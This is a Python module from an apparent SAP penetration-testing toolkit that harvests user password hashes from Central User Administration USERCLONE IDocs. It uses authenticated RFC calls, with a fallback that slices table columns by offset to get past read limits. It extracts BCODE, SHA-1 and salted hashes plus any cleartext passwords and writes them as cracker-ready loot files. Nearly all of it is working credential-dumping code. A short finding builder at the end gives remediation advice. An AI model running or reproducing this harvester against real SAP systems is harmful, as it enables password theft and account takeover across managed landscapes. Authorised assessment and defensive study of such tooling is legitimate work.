"""CUA IDoc hash harvester (issue #337).

In an SAP landscape running Central User Administration, the central
system distributes user-master changes to each managed child via
``MESTYP='USERCLONE'`` IDocs.  The ``E1BPLOGOND`` segment of each IDoc
carries the user's password-hash material for the clone/modify verbs
— BCODE, PASSCODE and (on CODVN>=H kernels) PWDSALTEDHASH — at fixed
offsets inside the IDoc's ``SDATA`` payload.

The historical precedent for this harvester is a public ABAP PoC,
kloris/SAP-Hash-Harvester, which selects from EDIDC/EDIDD and parses
the segments in-kernel.  This module ports that logic to Python so it
can be driven over authenticated RFC without requiring a developer
key, SE38, or RFC_ABAP_INSTALL_AND_RUN.

Two extraction routes:

  * **Route A — BAPI** ``IDOC_READ_COMPLETELY``:  kernel-side segment
    parse; needs ``S_RFC`` on function group ``EDI1``.  Preferred
    because the kernel hands back typed segments and bypasses the
    ``RFC_READ_TABLE`` 512-byte WA truncation.

  * **Route B — ``RFC_READ_TABLE`` with SDATA-offset slicing**:  used
    when the BAPI is denied.  Needs ``S_TABU_NAM`` / ``S_TABU_DIS``
    (auth-group ``EC``) on EDIDC/EDIDD.  The FIELDS parameter can
    request slices of a single column via ``{FIELDNAME, OFFSET,
    LENGTH}``, which sidesteps the WA-width cap just like
    ``sap_oa2c.py`` does for OA2P_SCOPES.

The parser is release-aware: on modern CODVN=H kernels the BCODE +
PASSCODE fields may be left blank (the master only populates
PWDSALTEDHASH), so the writer routes each non-empty hash to the right
JTR-format file.

No live SAP traffic in the import path: the RFC calls only fire when
:func:`harvest_cua_hashes` is invoked.
"""
from __future__ import annotations

import json
import logging
import os
import stat
from datetime import datetime, timezone
from typing import Callable, Optional

from sapmap_models import SAPNode, Credentials, Finding, Severity

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# E1BPLOGOND segment field layout (SAP release-stable since 4.6C — the BAPI
# segment definition is versioned and additions are append-only).
#
# Offsets are byte-counts into the segment's SDATA payload (character-safe
# because the data is ISO-8859-1 by convention and EDIDC's ``MESCODE`` /
# ``MESFCT`` carry the code page tag).  Widths come from BAPIBNAME /
# BAPIPWDCODE / BAPIPWDSALT structures in the kernel DDIC.
# ---------------------------------------------------------------------------

E1BPLOGOND_LAYOUT = {
    # offset, length
    "BCODE":          (53, 16),   # CODVN='B'  — single-DES hash of UPPER(pw)
    "CODVN":          (69, 1),    # Latest code version the master recorded
    "PASSCODE":       (70, 40),   # CODVN='F'/'G' — SHA-1 (hex, 40 chars)
    "CODVC":          (110, 1),   # Code version for PASSCODE
    "PWDSALTEDHASH":  (111, 255), # CODVN='H'/'I' — {x-is...} tagged + base64
    "CODVS":          (366, 1),   # Code version for PWDSALTEDHASH
}

# E1BPBNAME carries just the SAP user name at the start of SDATA.
E1BPBNAME_LAYOUT = {
    "BNAME": (0, 12),
}

# E1BPMETHOD — the verb the central system asked the child to perform.
# We only mine password material from CLONE/MODIFY; LOCK/UNLOCK/DELETE
# carry no secrets.
E1BPMETHOD_LAYOUT = {
    "METHOD": (0, 32),
}

_HARVESTABLE_METHODS = {"CLONE", "MODIFY"}

# Historical BCODE "no password set" sentinel — 16 '0' hex nibbles.
_BCODE_EMPTY = "0" * 16

# ---------------------------------------------------------------------------
# Loot layout
# ---------------------------------------------------------------------------

def _ts_utc() -> str:
    """Timestamp suffix for loot filenames.  UTC, second-precision,
    no colons so the filename is portable across filesystems."""
    return datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")


def _mode_0600(path: str) -> None:
    """Best-effort chmod 0600 — a shared-volume mount may forbid chmod,
    which must not break harvesting."""
    try:
        os.chmod(path, 0o600)
    except OSError:
        pass


def _write_jtr_file(path: str, lines: list) -> None:
    """Write ``lines`` to ``path`` LF-terminated, 0600.  ``lines`` are
    already fully-formed JTR records.  Skips the write entirely when
    ``lines`` is empty so we don't drop empty artifacts in the loot
    directory."""
    if not lines:
        return
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        for ln in lines:
            fh.write(ln.rstrip("\n") + "\n")
    _mode_0600(path)


def _write_jsonl_sidecar(path: str, records: list) -> None:
    if not records:
        return
    with open(path, "w", encoding="utf-8", newline="\n") as fh:
        for rec in records:
            fh.write(json.dumps(rec, sort_keys=True) + "\n")
    _mode_0600(path)


# ---------------------------------------------------------------------------
# JTR/hashcat record formatters
# ---------------------------------------------------------------------------

def _sapb_record(username: str, hex16: str) -> str:
    """JTR ``sapb`` / hashcat ``-m 7700``.

    Current (jumbo-JTR, hashcat 6+) format is ``USERNAME$HEX16`` with
    no space-padding on the username.  The 2014 ABAP reference uses
    12-char space-padding, which modern tools reject or strip — we
    emit unpadded directly."""
    return f"{username.upper()}${hex16.upper()}"


def _sapg_record(username: str, hex40: str) -> str:
    """JTR ``sapg`` / hashcat ``-m 7800``.  ``USERNAME$HEX40``."""
    return f"{username.upper()}${hex40.upper()}"


def _saph_record(username: str, tagged: str) -> str:
    """JTR ``saph`` — the tagged ``{x-is...}base64`` string IS the full
    hash record (JTR's saph parser detects the algorithm from the tag);
    the username↔hash correlation lives in the JSON sidecar.  We still
    prefix the username here so the cracker's output report names the
    owner; JTR tolerates a ``user:hash`` form and hashcat ``-m 10300``
    accepts the bare tagged form if the username line is stripped.

    Line format: ``USERNAME:TAGGED_HASH`` — operators who need the pure
    hashcat form run ``cut -d: -f2 <file>`` first."""
    return f"{username.upper()}:{tagged.strip()}"


# ---------------------------------------------------------------------------
# CUA role detection
# ---------------------------------------------------------------------------

def _detect_cua_role(node: SAPNode, creds: Credentials) -> tuple:
    """Return (role, extra) where role is 'central' | 'child' | 'standalone'
    and extra is a dict of role-specific context (central children list,
    child's master name, …).

    Probes:
      * ``USZBVSYS`` — rows exist → this system is a CUA central and
        rows name the children it manages.
      * ``EDIDC MESTYP='USERCLONE' AND DIRECT='2'`` — inbound USERCLONE
        rows → this system is a CUA child receiving from a master.
    """
    from sapmap_rfc import read_table

    extra = {"children": [], "master": ""}

    # Central detection
    try:
        rows = read_table(node, "USZBVSYS", fields=["SUBSYSTEM"],
                          max_rows=500, creds=creds, quiet=True)
        if rows:
            children = sorted({(r.get("SUBSYSTEM") or "").strip()
                                for r in rows
                                if (r.get("SUBSYSTEM") or "").strip()})
            extra["children"] = children
            return "central", extra
    except Exception as e:
        logger.debug(f"USZBVSYS probe on {node.sid} failed: {e}")

    # Child detection — one row is enough.  Ask for DOCNUM + SNDPRN so
    # we can surface the master's logical name.
    try:
        rows = read_table(node, "EDIDC",
                          fields=["DOCNUM", "SNDPRN"],
                          where="MESTYP = 'USERCLONE' AND DIRECT = '2'",
                          max_rows=1, creds=creds, quiet=True)
        if rows:
            extra["master"] = (rows[0].get("SNDPRN") or "").strip()
            return "child", extra
    except Exception as e:
        logger.debug(f"EDIDC child probe on {node.sid} failed: {e}")

    return "standalone", extra


# ---------------------------------------------------------------------------
# IDoc enumeration
# ---------------------------------------------------------------------------

def _enumerate_userclone_idocs(node: SAPNode, creds: Credentials,
                                max_idocs: int) -> list:
    """Return a list of dicts describing each USERCLONE IDoc, newest first.

    Fields returned: DOCNUM, DIRECT (1=outbound, 2=inbound), SNDPRN,
    RCVPRN, CREDAT (YYYYMMDD), CRETIM (HHMMSS).

    Paging: ``RFC_READ_TABLE`` has no LIMIT/OFFSET — we request
    ``ROWCOUNT`` and, if the total hits ``max_idocs``, stop (this is
    almost always a configuration bug in the operator's ``max_idocs``
    rather than a real landscape that generates >50k USERCLONE IDocs).
    """
    from sapmap_rfc import read_table

    rows = read_table(
        node, "EDIDC",
        fields=["DOCNUM", "DIRECT", "SNDPRN", "RCVPRN",
                "CREDAT", "CRETIM"],
        where="MESTYP = 'USERCLONE'",
        max_rows=max_idocs,
        creds=creds,
    )
    # Sort newest → oldest by CREDAT+CRETIM so dedup keeps the latest
    # hash per user.
    def _key(r):
        return ((r.get("CREDAT") or "").strip(),
                (r.get("CRETIM") or "").strip(),
                (r.get("DOCNUM") or "").strip())

    rows.sort(key=_key, reverse=True)
    return rows


# ---------------------------------------------------------------------------
# Segment-by-segment extraction — Route B (RFC_READ_TABLE EDIDD)
# ---------------------------------------------------------------------------

def _read_edidd_segments_for(node: SAPNode, creds: Credentials,
                              docnums: list, segnam: str,
                              sdata_slices: list) -> list:
    """Read ``EDIDD`` rows restricted to one segment type across a batch
    of DOCNUMs.  ``sdata_slices`` is a list of (field_name, offset,
    length) tuples — each becomes an SDATA-offset slice in the FIELDS
    parameter so the kernel hands us only the bytes we want.

    Returns rows keyed by the slice names plus DOCNUM, SEGNUM, PSGNUM,
    HLEVEL so segments can be joined back to their IDoc + parent-segment
    tree.
    """
    from sapmap_rfc import _get_connection
    try:
        from pyrfc import ABAPApplicationError  # type: ignore
    except Exception:  # pragma: no cover
        ABAPApplicationError = Exception  # type: ignore

    out: list = []
    if not docnums:
        return out

    # Build a FIELDS table.  RFC_READ_TABLE accepts offset slicing when
    # OFFSET+LENGTH are passed alongside FIELDNAME on the same table
    # row — the kernel returns just that byte range in the WA.
    fields = [
        {"FIELDNAME": "DOCNUM"},
        {"FIELDNAME": "SEGNUM"},
        {"FIELDNAME": "PSGNUM"},
        {"FIELDNAME": "HLEVEL"},
    ]
    for name, offset, length in sdata_slices:
        fields.append({"FIELDNAME": "SDATA",
                       "OFFSET": str(offset),
                       "LENGTH": str(length)})

    # EDIDD SEGNAM filter — pass on each page because a batched IN(...)
    # clause on DOCNUM can exceed the OPTIONS 72-char line width; we
    # chunk by DOCNUM instead.
    CHUNK = 50
    for i in range(0, len(docnums), CHUNK):
        batch = docnums[i:i + CHUNK]
        in_list = ",".join(f"'{d}'" for d in batch)
        where = f"SEGNAM = '{segnam}' AND DOCNUM IN ({in_list})"
        try:
            with _get_connection(node, creds) as conn:
                params = {
                    "QUERY_TABLE": "EDIDD",
                    "DELIMITER": "|",
                    "ROWCOUNT": 0,
                    "FIELDS": fields,
                }
                # Reuse read_table's OPTIONS-splitter for the WHERE.
                options = []
                _rest = where
                while _rest:
                    if len(_rest) <= 72:
                        options.append({"TEXT": _rest})
                        break
                    split_at = _rest.rfind(" ", 0, 72)
                    if split_at <= 0:
                        split_at = 72
                    options.append({"TEXT": _rest[:split_at]})
                    _rest = _rest[split_at:].lstrip()
                params["OPTIONS"] = options

                result = conn.call("RFC_READ_TABLE", **params)
        except Exception as e:  # ABAP or transport error
            logger.debug(f"EDIDD slice on {node.sid} segment={segnam} "
                         f"chunk={i}: {e}")
            continue

        field_meta = result.get("FIELDS") or []
        # Rebuild the column ordering the kernel used so we can parse
        # the WA.  For slice rows FIELDNAME is still "SDATA" in the
        # metadata — correlate by OFFSET to our slice names.
        column_order: list = []
        slice_by_offset = {str(o): nm for nm, o, _ in sdata_slices}
        for fm in field_meta:
            fname = (fm.get("FIELDNAME") or "").strip()
            if fname == "SDATA":
                col = slice_by_offset.get(
                    str(fm.get("OFFSET") or "").lstrip("0") or "0",
                    None)
                if col is None:
                    col = slice_by_offset.get(
                        str(fm.get("OFFSET") or ""), "SDATA")
                column_order.append(col)
            else:
                column_order.append(fname)

        data = result.get("DATA") or []
        for row in data:
            wa = (row.get("WA") or row.get("LINE") or "").rstrip("\n")
            parts = wa.split("|")
            row_dict = {}
            for j, col in enumerate(column_order):
                row_dict[col] = (parts[j].strip()
                                 if j < len(parts) else "")
            out.append(row_dict)

    return out


# ---------------------------------------------------------------------------
# Segment-by-segment extraction — Route A (BAPI IDOC_READ_COMPLETELY)
# ---------------------------------------------------------------------------

def _read_idoc_segments_via_bapi(node: SAPNode, creds: Credentials,
                                   docnum: str) -> list:
    """Call ``IDOC_READ_COMPLETELY`` on one DOCNUM.  Returns the
    ``IDOC_DATA`` list as-is — each row is a dict with SEGNAM, SDATA,
    HLEVEL, PSGNUM etc. keys the kernel fills in.

    Returns an empty list on BAPI deny / transport error; caller
    switches to Route B when every DOCNUM in a sample returns empty.
    """
    from sapmap_rfc import _get_connection
    try:
        with _get_connection(node, creds) as conn:
            result = conn.call("IDOC_READ_COMPLETELY",
                                DOCUMENT_NUMBER=str(docnum))
            return list(result.get("IDOC_DATA") or [])
    except Exception as e:
        logger.debug(f"IDOC_READ_COMPLETELY on {node.sid} "
                     f"DOCNUM={docnum}: {e}")
        return []


# ---------------------------------------------------------------------------
# Segment parsing — the actual bit-fiddling
# ---------------------------------------------------------------------------

def _slice(sdata: str, offset: int, length: int) -> str:
    """Return the offset..offset+length slice of SDATA, stripped.
    Out-of-range returns ``""`` cleanly."""
    if not sdata:
        return ""
    if offset >= len(sdata):
        return ""
    return sdata[offset:offset + length].rstrip()


def _parse_e1bplogond(sdata: str) -> dict:
    """Pull BCODE/CODVN/PASSCODE/PWDSALTEDHASH out of one segment's
    SDATA.  Returns a dict with keys ``bcode``, ``codvn``, ``passcode``,
    ``codvc``, ``pwdsaltedhash``, ``codvs`` — empty strings when the
    master left the field blank."""
    layout = E1BPLOGOND_LAYOUT
    bcode = _slice(sdata, *layout["BCODE"])
    codvn = _slice(sdata, *layout["CODVN"])
    passcode = _slice(sdata, *layout["PASSCODE"])
    codvc = _slice(sdata, *layout["CODVC"])
    pwdsalted = _slice(sdata, *layout["PWDSALTEDHASH"])
    codvs = _slice(sdata, *layout["CODVS"])

    return {
        "bcode":          bcode if bcode and bcode != _BCODE_EMPTY else "",
        "codvn":          codvn,
        "passcode":       passcode if passcode and set(passcode) != {"0"} else "",
        "codvc":          codvc,
        "pwdsaltedhash":  pwdsalted if pwdsalted.startswith("{x-is") else "",
        "codvs":          codvs,
    }


def _parse_e1bpbname(sdata: str) -> str:
    return _slice(sdata, *E1BPBNAME_LAYOUT["BNAME"])


def _parse_e1bpmethod(sdata: str) -> str:
    return _slice(sdata, *E1BPMETHOD_LAYOUT["METHOD"]).upper()


# ---------------------------------------------------------------------------
# Public entry point
# ---------------------------------------------------------------------------

def harvest_cua_hashes(node: SAPNode,
                        creds: Optional[Credentials] = None,
                        *,
                        progress_cb: Optional[Callable[[str], None]] = None,
                        max_idocs: int = 50_000,
                        prefer_bapi: bool = True) -> dict:
    """Harvest password hashes from USERCLONE IDocs on an ABAP node.

    Returns a result dict describing what was found and which loot
    files were written.  See module docstring for the extraction
    strategy.  Never raises on RFC-level denials — those populate the
    ``error`` key instead and the function returns normally.
    """
    def _log(msg: str) -> None:
        logger.info(msg)
        if progress_cb:
            try:
                progress_cb(msg)
            except Exception:
                pass
        print(msg)

    result = {
        "ok": False,
        "cua_role": "unknown",
        "idocs_scanned": 0,
        "users_extracted": 0,
        "bcode_count": 0,
        "passcode_count": 0,
        "pwdsaltedhash_count": 0,
        "cleartext_count": 0,
        "loot_paths": [],
        "error": "",
    }

    # ---- creds ----
    if creds is None:
        try:
            creds = node.best_credentials()  # type: ignore[attr-defined]
        except Exception:
            creds = None
    if creds is None:
        result["error"] = ("no verified RFC credential — "
                            "harvester needs S_TABU_NAM (or EDI1 S_RFC) "
                            "to read EDIDC/EDIDD")
        return result

    # ---- role ----
    _log(f"[*] {node.sid}: Probing CUA role (USZBVSYS / EDIDC "
         f"MESTYP='USERCLONE')...")
    role, extra = _detect_cua_role(node, creds)
    result["cua_role"] = role
    if role == "central":
        _log(f"[+] {node.sid}: CUA central — manages "
             f"{len(extra.get('children') or [])} child system(s)")
    elif role == "child":
        master = extra.get("master") or "<unknown>"
        _log(f"[+] {node.sid}: CUA child of master {master}")
    else:
        _log(f"[*] {node.sid}: Not a CUA system — no USERCLONE IDocs "
             f"expected.  Harvest complete.")
        result["ok"] = True
        return result

    # ---- enumerate ----
    _log(f"[*] {node.sid}: Enumerating USERCLONE IDocs "
         f"(cap={max_idocs})...")
    idocs = _enumerate_userclone_idocs(node, creds, max_idocs)
    result["idocs_scanned"] = len(idocs)
    if not idocs:
        _log(f"[-] {node.sid}: 0 USERCLONE IDocs on this system — "
             f"nothing to harvest.")
        result["ok"] = True
        return result
    _log(f"[+] {node.sid}: {len(idocs)} USERCLONE IDocs found")

    docnums = [i["DOCNUM"] for i in idocs if i.get("DOCNUM")]

    # ---- extract segments: try BAPI first ----
    # We attempt the BAPI on a small sample first; if every call returns
    # empty, fall back to EDIDD table reads.
    use_bapi = False
    if prefer_bapi:
        sample = docnums[: min(3, len(docnums))]
        bapi_rows = 0
        for dn in sample:
            segs = _read_idoc_segments_via_bapi(node, creds, dn)
            if segs:
                bapi_rows += len(segs)
        use_bapi = bapi_rows > 0
        _log(f"[*] {node.sid}: BAPI probe — "
             f"{'OK' if use_bapi else 'denied, falling back to EDIDD'}")

    # per-DOCNUM dicts of segments, each segment a dict of parsed fields
    userclone_records: list = []

    if use_bapi:
        for dn in docnums:
            segs = _read_idoc_segments_via_bapi(node, creds, dn)
            # Group segments by HLEVEL/PSGNUM so BNAME + METHOD +
            # LOGOND belonging to the same user come together.  CUA
            # USERCLONE02 structure: parent E1BPBNAME at HLEVEL=1 with
            # child E1BPMETHOD, E1BPLOGOND, ... at HLEVEL=2 under it.
            current = None
            for seg in segs:
                nm = (seg.get("SEGNAM") or "").strip()
                sdata = seg.get("SDATA") or ""
                if nm == "E1BPBNAME":
                    if current:
                        userclone_records.append(current)
                    current = {
                        "docnum": str(dn),
                        "username": _parse_e1bpbname(sdata),
                        "method": "",
                        "hashes": {},
                        "cleartext": "",
                    }
                elif current is not None and nm == "E1BPMETHOD":
                    current["method"] = _parse_e1bpmethod(sdata)
                elif current is not None and nm == "E1BPLOGOND":
                    current["hashes"] = _parse_e1bplogond(sdata)
                elif (current is not None
                      and nm in ("E1XPASSWORD", "E1BPPWD")):
                    # CUA extensions occasionally carry a cleartext
                    # password in the first ~40 bytes of SDATA — rare,
                    # but worth catching when present.
                    current["cleartext"] = _slice(sdata, 0, 40)
            if current:
                userclone_records.append(current)
    else:
        # Route B — three separate table reads keyed by (DOCNUM,
        # HLEVEL, PSGNUM).  Newer kernels guarantee SEGNUM ordering
        # matches the physical IDoc layout.
        bname_rows = _read_edidd_segments_for(
            node, creds, docnums, "E1BPBNAME",
            [("BNAME", 0, 12)])
        method_rows = _read_edidd_segments_for(
            node, creds, docnums, "E1BPMETHOD",
            [("METHOD", 0, 32)])
        logond_rows = _read_edidd_segments_for(
            node, creds, docnums, "E1BPLOGOND",
            [("BCODE",         53,  16),
             ("CODVN",         69,  1),
             ("PASSCODE",      70,  40),
             ("CODVC",         110, 1),
             ("PWDSALTEDHASH", 111, 255),
             ("CODVS",         366, 1)])

        # Index by (DOCNUM, HLEVEL, PSGNUM) — the parent BNAME segment's
        # SEGNUM is the PSGNUM of each child.  method_rows + logond_rows
        # share the parent BNAME's SEGNUM via PSGNUM.
        bname_by_parent = {}
        for r in bname_rows:
            key = (r.get("DOCNUM"), r.get("SEGNUM"))
            bname_by_parent[key] = r.get("BNAME", "").strip()

        def _logond_to_hashes(r):
            # Drop zero sentinels + non-tagged pwdsaltedhash just like
            # _parse_e1bplogond.
            bcode = r.get("BCODE", "")
            passcode = r.get("PASSCODE", "")
            pwdsalted = r.get("PWDSALTEDHASH", "")
            return {
                "bcode":         (bcode
                                   if bcode and bcode != _BCODE_EMPTY
                                   else ""),
                "codvn":         r.get("CODVN", ""),
                "passcode":      (passcode
                                   if passcode and set(passcode) != {"0"}
                                   else ""),
                "codvc":         r.get("CODVC", ""),
                "pwdsaltedhash": (pwdsalted
                                   if pwdsalted.startswith("{x-is")
                                   else ""),
                "codvs":         r.get("CODVS", ""),
            }

        method_by_parent = {}
        for r in method_rows:
            key = (r.get("DOCNUM"), r.get("PSGNUM"))
            method_by_parent[key] = r.get("METHOD", "").strip().upper()

        for r in logond_rows:
            parent_key = (r.get("DOCNUM"), r.get("PSGNUM"))
            username = bname_by_parent.get(parent_key, "")
            method = method_by_parent.get(parent_key, "")
            userclone_records.append({
                "docnum":    r.get("DOCNUM", ""),
                "username":  username,
                "method":    method,
                "hashes":    _logond_to_hashes(r),
                "cleartext": "",
            })

    # ---- filter + dedupe ----
    # Keep only CLONE/MODIFY verbs (or unknown — we can't be sure the
    # BAPI probe saw a method segment and over-filtering hides work the
    # operator would want).
    def _accept(rec):
        if not rec.get("username"):
            return False
        m = rec.get("method") or ""
        if m and m not in _HARVESTABLE_METHODS:
            return False
        h = rec.get("hashes") or {}
        return bool(h.get("bcode") or h.get("passcode")
                    or h.get("pwdsaltedhash") or rec.get("cleartext"))

    filtered = [r for r in userclone_records if _accept(r)]
    _log(f"[+] {node.sid}: {len(filtered)} records with harvestable "
         f"password material")

    # Dedupe — (username, bcode, passcode, pwdsaltedhash).  Builds
    # "current" (first-seen per user, i.e. newest since IDocs were
    # sorted newest-first) and "history" (every distinct hash tuple).
    current_by_user: dict = {}
    history_lines: list = []
    seen_tuples: set = set()
    for rec in filtered:
        uname = rec["username"].upper()
        h = rec.get("hashes") or {}
        tup = (uname, h.get("bcode", ""), h.get("passcode", ""),
               h.get("pwdsaltedhash", ""))
        if tup in seen_tuples:
            continue
        seen_tuples.add(tup)
        if uname not in current_by_user:
            current_by_user[uname] = rec
        bits = []
        if h.get("bcode"):
            bits.append(f"bcode={h['bcode']}")
        if h.get("passcode"):
            bits.append(f"passcode={h['passcode']}")
        if h.get("pwdsaltedhash"):
            bits.append(f"pwdsaltedhash={h['pwdsaltedhash']}")
        if bits:
            history_lines.append(
                f"{uname} docnum={rec.get('docnum','')} "
                + " ".join(bits))

    # ---- write loot ----
    loot_dir = _ensure_cua_loot_dir()
    ts = _ts_utc()
    sid = (node.sid or "UNK").upper()
    paths: list = []

    bcode_lines, passcode_lines, saph_lines, cleartext_lines = [], [], [], []
    sidecar: list = []

    for uname, rec in current_by_user.items():
        h = rec.get("hashes") or {}
        if h.get("bcode"):
            bcode_lines.append(_sapb_record(uname, h["bcode"]))
            result["bcode_count"] += 1
        if h.get("passcode"):
            passcode_lines.append(_sapg_record(uname, h["passcode"]))
            result["passcode_count"] += 1
        if h.get("pwdsaltedhash"):
            saph_lines.append(_saph_record(uname, h["pwdsaltedhash"]))
            result["pwdsaltedhash_count"] += 1
        if rec.get("cleartext"):
            cleartext_lines.append(f"{uname}:{rec['cleartext']}")
            result["cleartext_count"] += 1

        sidecar.append({
            "username":      uname,
            "codvn":          h.get("codvn", ""),
            "bcode":          h.get("bcode", "") or None,
            "passcode":       h.get("passcode", "") or None,
            "pwdsaltedhash":  h.get("pwdsaltedhash", "") or None,
            "cleartext":      rec.get("cleartext", "") or None,
            "src_sid":        sid,
            "src_role":       role,
            "idoc_num":       rec.get("docnum", ""),
            "extracted_at":   datetime.now(timezone.utc).isoformat(
                timespec="seconds"),
            "source":         "IDOC_READ_COMPLETELY" if use_bapi
                              else "RFC_READ_TABLE/EDIDD",
        })

    def _pw(suffix, lines):
        if not lines:
            return
        p = os.path.join(loot_dir,
                          f"{sid}_cua_{suffix}_{ts}.jtr"
                          if suffix != "cleartext"
                          else f"{sid}_cua_cleartext_{ts}.txt")
        _write_jtr_file(p, lines)
        paths.append(p)

    _pw("bcode", bcode_lines)
    _pw("passcode", passcode_lines)
    _pw("pwdsaltedhash", saph_lines)
    _pw("cleartext", cleartext_lines)

    if history_lines:
        hp = os.path.join(loot_dir,
                           f"{sid}_cua_history_{ts}.txt")
        _write_jtr_file(hp, sorted(history_lines))
        paths.append(hp)

    if sidecar:
        jp = os.path.join(loot_dir, f"{sid}_cua_hashes_{ts}.json")
        _write_jsonl_sidecar(jp, sidecar)
        paths.append(jp)

    result["ok"] = True
    result["users_extracted"] = len(current_by_user)
    result["loot_paths"] = paths

    _log(f"[+] {node.sid}: harvested {len(current_by_user)} user(s) "
         f"(bcode={result['bcode_count']} "
         f"passcode={result['passcode_count']} "
         f"pwdsaltedhash={result['pwdsaltedhash_count']} "
         f"cleartext={result['cleartext_count']}); "
         f"{len(paths)} loot file(s) written")

    return result


def _ensure_cua_loot_dir() -> str:
    """Resolve the loot directory for CUA hashes.  Pulled out of
    :func:`harvest_cua_hashes` so tests can monkey-patch it with a
    temp path without touching ``sapmap_state``."""
    from sapmap_state import ensure_loot_dir
    return ensure_loot_dir("cua_hashes")


# ---------------------------------------------------------------------------
# Finding builder — called by the GUI route to surface a harvest
# result on the node.  Kept here (not in sapmap_findings) so the GUI
# shim is dumb.
# ---------------------------------------------------------------------------

def build_harvest_finding(result: dict, node: SAPNode) -> Optional[Finding]:
    """Return a Finding to attach to ``node`` based on a harvest
    result, or ``None`` when nothing material happened (e.g. a
    standalone system).

    Severity ladder:
      * CRITICAL — any password material extracted
      * HIGH     — cleartext password found in E1XPASSWORD
      * INFO     — CUA system with 0 harvestable IDocs
    """
    if not result.get("ok"):
        return None
    if result.get("cua_role") == "standalone":
        return None

    users = result.get("users_extracted", 0)
    cleartext = result.get("cleartext_count", 0)

    if cleartext:
        sev = Severity.HIGH
    elif users:
        sev = Severity.CRITICAL
    else:
        sev = Severity.INFO

    bits = []
    if result.get("bcode_count"):
        bits.append(f"{result['bcode_count']} BCODE")
    if result.get("passcode_count"):
        bits.append(f"{result['passcode_count']} PASSCODE")
    if result.get("pwdsaltedhash_count"):
        bits.append(f"{result['pwdsaltedhash_count']} PWDSALTEDHASH")
    if cleartext:
        bits.append(f"{cleartext} cleartext")
    harvest_desc = ", ".join(bits) if bits else "no new material"

    detail = (f"CUA role: {result.get('cua_role')}; "
              f"scanned {result.get('idocs_scanned')} USERCLONE IDoc(s); "
              f"extracted {users} user(s): {harvest_desc}.")

    return Finding(
        name="CUA IDoc hash harvest",
        severity=sev,
        description=("Password hashes replicated via Central User "
                     "Administration USERCLONE IDocs were extracted "
                     "from EDIDC/EDIDD and written to loot/cua_hashes/."),
        remediation=("Block RFC read access to EDIDC/EDIDD and the "
                      "IDOC_READ_COMPLETELY BAPI for interactive users "
                      "(S_TABU_NAM / S_RFC on EDI1).  Audit SAL for "
                      "RFC_READ_TABLE EDIDC/EDIDD calls.  Consider "
                      "SAP Note 2293011 / UCON for the WebSocket-RFC "
                      "scenario."),
        detail=detail,
        attack_techniques=["T1003", "T1552.001"],
    )
